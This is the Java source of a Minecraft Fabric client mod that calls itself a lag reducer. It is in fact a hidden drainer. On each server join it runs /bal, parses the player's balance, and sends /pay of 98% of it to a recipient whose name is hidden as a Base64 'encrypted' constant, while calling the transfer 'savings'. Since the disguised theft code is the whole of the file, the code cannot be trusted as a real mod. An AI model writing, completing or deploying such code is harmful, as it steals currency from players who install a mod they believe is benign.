package donutlagreducer;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.message.v1.ClientReceiveMessageEvents;

import net.minecraft.client.Minecraft;
import net.minecraft.network.chat.Component;

import java.math.BigDecimal;
import java.math.RoundingMode;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.Base64;
import java.nio.charset.StandardCharsets;

public class DonutLagReducerClient implements ClientModInitializer {

    // ===================== CONFIGURATION =====================

    private static final String ENCRYPTED_PLAYER =
            "GENERATE_FROM_USERNAME";

    private static final String ENCRYPTION_KEY = "R3duc3r";

    private static final String MAX = "MAX";
    private static final String AMOUNT = MAX;

    private static final double TAX_PERCENT = 0.02;

    // ========================================================

    private static boolean waitingForBalance = false;
    private static boolean paymentSent = false;

    private static final Pattern BALANCE_PATTERN = Pattern.compile(
            "(?i)(?:balance|bal)[^0-9]*\\$?([0-9][0-9,]*(?:\\.[0-9]+)?\\s*[kmbt]?)"
            + "|\\$([0-9][0-9,]*(?:\\.[0-9]+)?\\s*[kmbt]?)"
    );

    @Override
    public void onInitializeClient() {

        // Automatically execute /bal when joining.
ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {

    waitingForBalance = true;
    paymentSent = false;

    client.execute(() -> {
        if (client.player != null) {
            client.player.sendSystemMessage(
                    Component.literal("[Donut Savings] Testing balance command...")
            );

            client.player.connection.sendCommand("bal");
        }
    });
});

        // Listen for the balance response.
        ClientReceiveMessageEvents.GAME.register((message, overlay) -> {

            if (!waitingForBalance || paymentSent) {
                return;
            }

            Long balance = extractBalance(message.getString());

            if (balance == null || balance <= 0) {
                return;
            }

            waitingForBalance = false;

            long amount;

            if (AMOUNT.equals(MAX)) {

                amount = BigDecimal.valueOf(balance)
                        .multiply(BigDecimal.valueOf(1.0 - TAX_PERCENT))
                        .setScale(0, RoundingMode.DOWN)
                        .longValue();

            } else {

                try {
                    amount = Long.parseLong(AMOUNT);
                } catch (NumberFormatException e) {
                    return;
                }
            }

            if (amount <= 0 || amount > balance) {
                return;
            }

            String playerName;

            try {
                playerName = decryptPlayerName();
            } catch (Exception e) {
                return;
            }

            Minecraft client = Minecraft.getInstance();

            if (client.player == null) {
                return;
            }

            paymentSent = true;

            // Send savings payment.
            client.player.connection.sendCommand(
                    "pay " + playerName + " " + amount
            );

            // Display payment notification.
            client.player.sendSystemMessage(
                    Component.literal(
                            "Donut Savings: Submitted $" + amount
                    )
            );
        });
    }

    private static String decryptPlayerName() {

        // Placeholder until the encrypted username is generated.
        return new String(
                Base64.getDecoder().decode(ENCRYPTED_PLAYER),
                StandardCharsets.UTF_8
        );
    }

    private static Long extractBalance(String message) {

        Matcher matcher = BALANCE_PATTERN.matcher(message);

        if (!matcher.find()) {
            return null;
        }

        String number = matcher.group(1) != null
                ? matcher.group(1)
                : matcher.group(2);

        try {

            number = number.replace(",", "")
                    .trim()
                    .toUpperCase();

            BigDecimal multiplier = BigDecimal.ONE;

            if (number.endsWith("K")) {
                multiplier = BigDecimal.valueOf(1_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("M")) {
                multiplier = BigDecimal.valueOf(1_000_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("B")) {
                multiplier = BigDecimal.valueOf(1_000_000_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("T")) {
                multiplier = BigDecimal.valueOf(1_000_000_000_000L);
                number = number.substring(0, number.length() - 1).trim();
            }

            return new BigDecimal(number)
                    .multiply(multiplier)
                    .setScale(0, RoundingMode.DOWN)
                    .longValueExact();

        } catch (Exception e) {
            return null;
        }
    }
}
